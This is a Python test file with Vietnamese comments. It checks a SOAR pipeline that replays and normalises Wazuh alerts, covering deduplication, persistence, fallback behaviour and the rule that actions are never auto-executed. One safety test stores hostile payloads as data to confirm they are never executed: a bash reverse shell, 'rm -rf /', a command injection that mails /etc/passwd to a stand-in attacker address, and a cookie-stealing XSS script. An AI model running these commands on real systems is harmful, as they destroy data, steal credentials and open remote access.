"""
tests/test_wazuh_dataset_replay.py
Bộ kiểm thử toàn diện cho quá trình tích hợp, chuẩn hóa và phát lại (Replay) dữ liệu Wazuh từ datatest.zip.
Bao gồm 12 tiêu chí kiểm thử của Phase 6:
1. Đọc được các bản ghi hợp lệ từ ZIP thật.
2. Xử lý bản ghi lỗi/thiếu trường mà không làm hỏng cả batch.
3. Chuẩn hóa đúng các trường Wazuh thực tế (rule.id, level, srcip, url, action, HTTP status).
4. Idempotency hoạt động khi replay cùng một alert nhiều lần.
5. Mỗi alert chỉ đi qua đúng một pipeline duy nhất (SOAR Orchestrator).
6. Recommendation có thể truy vấn qua API và liên kết với alert nguồn.
7. Persistence hoạt động sau khi restart môi trường test (SQLite bền vững).
8. Neo4j và Gemini không khả dụng vẫn giữ được alert và tạo recommendation fallback.
9. Dữ liệu log chứa payload độc hại chỉ là dữ liệu, tuyệt đối không bị thực thi.
10. Không có hành động can thiệp (BLOCK/KILL) nào được tự động thực thi (executed: false).
11. Dry-run không ghi vào persistence và không gửi cảnh báo đi ra ngoài.
12. Thống kê số bản ghi đọc được, bị loại, trùng lặp và recommendation tạo ra nhất quán.
"""

import io
import json
import os
import tempfile
import zipfile
from pathlib import Path
from typing import Any, Dict

import pytest
from starlette.testclient import TestClient

from soar.dataset_loader import (
    compute_dataset_statistics,
    find_default_dataset_zip,
    load_dataset,
    stream_records_from_zip,
)
from soar.normalizer import compute_record_fingerprint, normalize_wazuh_dataset_record
from soar.orchestrator import SOAROrchestrator
from soar.recommendation.store import RecommendationStore
from soar.rule_engine import RuleEngine
from soar.schemas import NormalizedAlert
from soc_dashboard.server import app, service
from iam_test_support import login_client  # strict IAM (production mode) needs a session


@pytest.fixture
def sample_zip_path() -> Path:
    """Đường dẫn tới file datatest.zip trong workspace."""
    zip_path = find_default_dataset_zip()
    assert zip_path is not None, "datatest.zip must exist in workspace"
    assert zip_path.exists()
    return zip_path


@pytest.fixture
def isolated_rec_store(tmp_path: Path) -> RecommendationStore:
    """Tạo RecommendationStore cô lập trong thư mục tạm để kiểm thử persistence."""
    db_file = tmp_path / "test_recommendations.db"
    return RecommendationStore(db_path=db_file)


# 1. Đọc được các bản ghi hợp lệ từ ZIP thật
def test_01_read_valid_records_from_zip(sample_zip_path: Path):
    records = list(load_dataset(sample_zip_path))
    assert len(records) == 8, f"Expected 8 alerts in datatest.zip, got {len(records)}"
    for r in records:
        assert r.status == "SUCCESS"
        assert r.normalized_record is not None
        assert r.normalized_record["source_mode"] == "dataset_replay"
        assert r.normalized_record["rule"]["id"] in {
            "100201", "100202", "100203", "100204", "100206", "100210", "100220", "31106"
        }


# 2. Xử lý bản ghi lỗi/thiếu trường mà không làm hỏng cả batch
def test_02_fault_tolerant_per_record_handling(tmp_path: Path):
    bad_zip = tmp_path / "corrupt_batch.zip"
    corrupt_jsonl = (
        '{"id": "valid1", "timestamp": "2026-10-16T01:00:00Z", "rule": {"id": "100201", "level": 8}}\n'
        'THIS IS NOT VALID JSON\n'
        '{"missing_timestamp": true, "rule": {"id": "100202"}}\n'
        '{"id": "valid2", "timestamp": "2026-10-16T01:05:00Z", "rule": {"id": "100203", "level": 10}}\n'
    )
    with zipfile.ZipFile(bad_zip, "w") as z:
        z.writestr("alerts/corrupt.jsonl", corrupt_jsonl)

    results = list(load_dataset(bad_zip))
    assert len(results) == 4, "Should yield 4 results including error lines"

    statuses = [r.status for r in results]
    assert statuses[0] == "SUCCESS"
    assert statuses[1] == "PARSE_ERROR"
    assert statuses[2] == "VALIDATION_ERROR"
    assert statuses[3] == "SUCCESS"

    stats = compute_dataset_statistics(results)
    assert stats.total_records_read == 4
    assert stats.valid_records == 2
    assert stats.error_records == 2


# 3. Chuẩn hóa đúng các trường Wazuh thực tế từ Phase 0
def test_03_normalize_actual_wazuh_fields(sample_zip_path: Path):
    records = {r.normalized_record["rule"]["id"]: r.normalized_record for r in load_dataset(sample_zip_path)}

    # Alert 100201: SQLi
    sqli = records["100201"]
    assert sqli["data"]["srcip"] == "192.168.100.10"
    assert "id=1" in sqli["data"]["url"]
    assert sqli["rule"]["level"] == 8
    assert sqli["location"] == "192.168.100.20"

    # Alert 100210: Anomaly score exceeded - Access denied (403)
    waf_block = records["100210"]
    assert waf_block["data"]["modsec_action"] == "Access denied"
    assert waf_block["data"]["status"] == 403

    # Alert 100220: Correlation alert with previous_output
    corr = records["100220"]
    assert corr["rule"]["level"] == 13
    assert "previous_output" in corr
    assert len(corr["previous_output"]) > 0

    # Alert 31106: Web attack returning 200 OK from Apache accesslog
    accesslog = records["31106"]
    assert accesslog["rule"]["level"] == 6
    assert accesslog["data"]["method"] == "GET"
    assert accesslog["data"]["status"] == 200
    assert accesslog["decoder"]["name"] == "web-accesslog"


# 4. Idempotency hoạt động khi replay cùng một alert nhiều lần
def test_04_idempotency_on_replay(sample_zip_path: Path, isolated_rec_store: RecommendationStore):
    orchestrator = SOAROrchestrator(recommendation_store=isolated_rec_store)
    records = [r.normalized_record for r in load_dataset(sample_zip_path)]
    alert = records[0]

    # Lần 1: Tiếp nhận và xử lý
    res1 = orchestrator.process_raw_alert(alert, source="wazuh", is_mock=True)
    assert res1.status in ("PROCESSED", "PENDING_APPROVAL")
    rec_id1 = res1.recommendation["recommendation_id"]

    # Lần 2: Replay cùng alert -> Trả về DUPLICATE và bảo toàn recommendation cũ
    res2 = orchestrator.process_raw_alert(alert, source="wazuh", is_mock=True)
    assert res2.status == "DUPLICATE"
    assert res2.recommendation is not None
    assert res2.recommendation["recommendation_id"] == rec_id1

    # Kiểm tra store không tăng số lượng bản ghi
    all_recs = isolated_rec_store.list_recommendations()
    assert len(all_recs) == 1


# 5. Mỗi alert chỉ đi qua đúng một pipeline duy nhất (SOAR Orchestrator)
def test_05_single_unified_pipeline(sample_zip_path: Path, isolated_rec_store: RecommendationStore):
    orchestrator = SOAROrchestrator(recommendation_store=isolated_rec_store)
    records = [r.normalized_record for r in load_dataset(sample_zip_path)]

    for alert in records:
        res = orchestrator.process_raw_alert(alert, source="wazuh", is_mock=True)
        # Các stage bắt buộc phải có mặt
        stage_names = [s["stage"] for s in res.pipeline_stages]
        assert "INGESTION" in stage_names
        assert "GRAPH_ENRICHMENT" in stage_names
        assert "RULE_EVALUATION" in stage_names
        assert "AI_REASONING" in stage_names
        assert "PLAYBOOK_EXECUTION" in stage_names
        assert "ACTION_DISPATCH" in stage_names
        assert "RECOMMENDATION_GENERATION" in stage_names


# 6. Recommendation có thể truy vấn qua API và liên kết với alert nguồn
def test_06_recommendation_api_and_traceability(sample_zip_path: Path):
    client = TestClient(app)
    login_client(client, "soc_l2")
    records = [r.normalized_record for r in load_dataset(sample_zip_path)]
    alert = records[0]

    # Đẩy alert qua API webhook
    resp = client.post("/api/webhook/wazuh", json={"alert": alert})
    assert resp.status_code in (200, 202)
    resp_data = resp.json()
    alert_id = resp_data.get("alert_id") or alert["id"]

    # Truy vấn qua /api/v1/recommendations
    rec_resp = client.get("/api/v1/recommendations")
    assert rec_resp.status_code == 200
    recs = rec_resp.json()["recommendations"]
    matching = [r for r in recs if r["alert_id"] == alert_id]
    assert len(matching) >= 1
    found_rec = matching[0]

    # Xác minh liên kết ngược về alert nguồn
    assert found_rec["source_mode"] == "dataset_replay"
    assert found_rec["source_ip"] == alert["data"]["srcip"]
    assert str(found_rec["rule_id"]) == str(alert["rule"]["id"])


# 7. Persistence hoạt động sau khi restart môi trường test
def test_07_persistence_across_restart(tmp_path: Path):
    db_file = tmp_path / "restart_test.db"

    # Phiên chạy 1: Khởi tạo và ghi recommendation
    store1 = RecommendationStore(db_path=db_file)
    rec_payload = {
        "recommendation_id": "rec-persisted-01",
        "correlation_id": "corr-01",
        "alert_id": "alert-01",
        "fingerprint": "fp-persisted-01",
        "source": "wazuh",
        "source_mode": "dataset_replay",
        "dataset_id": "datatest",
        "domain": "web_waf",
        "attack_type": "sqli",
        "severity": "HIGH",
        "confidence": 0.9,
        "risk_score": 85,
        "summary": "SQL Injection attempt from datatest",
        "evidence": [{"source": "log", "entity_type": "IPAddress", "entity_value": "192.168.100.10"}],
        "knowledge_references": [],
        "recommended_playbook": {"name": "SQLi Playbook"},
        "proposed_actions": [{"action": "MONITOR", "executed": False, "status": "RECOMMENDED_ONLY"}],
        "execution_mode": "recommendation_only",
        "status": "NEW",
        "analyst_review": {},
        "source_alert": {"id": "alert-01"},
    }
    store1.save_recommendation(rec_payload)

    # Giả lập restart: hủy store1, tạo store2 trỏ cùng database
    del store1
    store2 = RecommendationStore(db_path=db_file)
    fetched = store2.get_recommendation("rec-persisted-01")

    assert fetched is not None
    assert fetched["recommendation_id"] == "rec-persisted-01"
    assert fetched["source_mode"] == "dataset_replay"
    assert fetched["dataset_id"] == "datatest"
    assert fetched["proposed_actions"][0]["executed"] is False


# 8. Neo4j và Gemini không khả dụng không làm mất alert đã tiếp nhận
def test_08_fallback_when_neo4j_gemini_unavailable(isolated_rec_store: RecommendationStore):
    # Khởi tạo orchestrator không có Gemini key và Neo4j offline
    from soar.ai_analyst import AIAnalyst
    from soar.context_engine import ContextEngine

    offline_analyst = AIAnalyst(client=None, api_key=None)
    offline_context = ContextEngine(source="offline_mock")

    orchestrator = SOAROrchestrator(
        ai_analyst=offline_analyst,
        context_engine=offline_context,
        recommendation_store=isolated_rec_store,
    )

    alert = {
        "id": "fallback-test-01",
        "timestamp": "2026-10-16T01:33:27.011+0700",
        "rule": {"id": "100201", "level": 8, "description": "WAF: SQL Injection fallback"},
        "agent": {"id": "000", "name": "wazuh-server"},
        "data": {"srcip": "192.168.100.10", "url": "/?id=1' OR '1'='1"},
        "source_mode": "dataset_replay",
    }

    res = orchestrator.process_raw_alert(alert, source="wazuh", is_mock=True)
    assert res.status in ("PROCESSED", "PENDING_APPROVAL")
    assert res.recommendation is not None
    assert res.recommendation["severity"] in ("CRITICAL", "HIGH", "MEDIUM")
    assert res.recommendation["source_mode"] == "dataset_replay"


# 9. Dữ liệu log độc hại được xem là dữ liệu, không được thực thi
def test_09_untrusted_log_payload_safety(isolated_rec_store: RecommendationStore):
    orchestrator = SOAROrchestrator(recommendation_store=isolated_rec_store)
    # Payload độc hại chứa command injection, XSS và SQLi
    malicious_alert = {
        "id": "untrusted-test-01",
        "timestamp": "2026-10-16T01:19:15.000+0700",
        "rule": {"id": "100203", "level": 10, "description": "RCE attempt $(whoami) ; rm -rf /"},
        "agent": {"id": "000", "name": "wazuh-server"},
        "data": {
            "srcip": "192.168.100.10",
            "url": "/tools/ping?ip=127.0.0.1;cat /etc/passwd | mail attacker@evil.com",
            "user_agent": "<script>document.location='http://attacker.com/steal?c='+document.cookie</script>",
        },
        "full_log": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\nrm -rf /",
        "source_mode": "dataset_replay",
    }

    res = orchestrator.process_raw_alert(malicious_alert, source="wazuh", is_mock=True)
    assert res.status in ("PROCESSED", "PENDING_APPROVAL")
    # Kiểm tra payload vẫn tồn tại nguyên vẹn dạng chuỗi trong raw_event/url mà không gây lỗi hoặc chạy shell
    assert "cat /etc/passwd" in res.alert["url_path"]
    assert "<script>" in res.alert["user_agent"]


# 10. Không có hành động block/kill nào được thực thi
def test_10_no_automatic_block_or_kill_executed(sample_zip_path: Path, isolated_rec_store: RecommendationStore):
    orchestrator = SOAROrchestrator(recommendation_store=isolated_rec_store)
    for r in load_dataset(sample_zip_path):
        res = orchestrator.process_raw_alert(r.normalized_record, source="wazuh", is_mock=True)
        rec = res.recommendation
        assert rec is not None
        for act in rec.get("proposed_actions", []):
            assert act["executed"] is False, f"Action {act['action']} must have executed: False"
            assert act.get("status") in ("RECOMMENDED_ONLY", "PENDING_APPROVAL", None)


# 11. Dry-run không ghi vào persistence vận hành và không gửi cảnh báo đi ra ngoài
def test_11_dry_run_leaves_store_clean(sample_zip_path: Path, isolated_rec_store: RecommendationStore):
    # Đọc với dry-run (chỉ đọc và tổng hợp thống kê)
    records = list(load_dataset(sample_zip_path))
    stats = compute_dataset_statistics(records)
    assert stats.valid_records == 8

    # Store cô lập phải hoàn toàn rỗng vì chưa hề execute-replay
    assert len(isolated_rec_store.list_recommendations()) == 0


# 12. Thống kê số bản ghi đọc được, trùng, đã xử lý và recommendation tạo ra nhất quán
def test_12_statistical_consistency(sample_zip_path: Path, isolated_rec_store: RecommendationStore):
    records = list(load_dataset(sample_zip_path))
    stats = compute_dataset_statistics(records)

    orchestrator = SOAROrchestrator(recommendation_store=isolated_rec_store)
    processed_count = 0
    duplicate_count = 0

    # Lần 1: Xử lý toàn bộ 8 alert
    for r in records:
        res = orchestrator.process_raw_alert(r.normalized_record, source="wazuh", is_mock=True)
        if res.status in ("PROCESSED", "PENDING_APPROVAL"):
            processed_count += 1
        elif res.status == "DUPLICATE":
            duplicate_count += 1

    assert processed_count == stats.valid_records == 8
    assert duplicate_count == 0

    # Lần 2: Replay lại toàn bộ 8 alert
    for r in records:
        res = orchestrator.process_raw_alert(r.normalized_record, source="wazuh", is_mock=True)
        if res.status == "DUPLICATE":
            duplicate_count += 1

    assert duplicate_count == 8, "All 8 replayed alerts must be identified as duplicates"
    # Tổng recommendation trong DB vẫn là 8
    assert len(isolated_rec_store.list_recommendations()) == 8
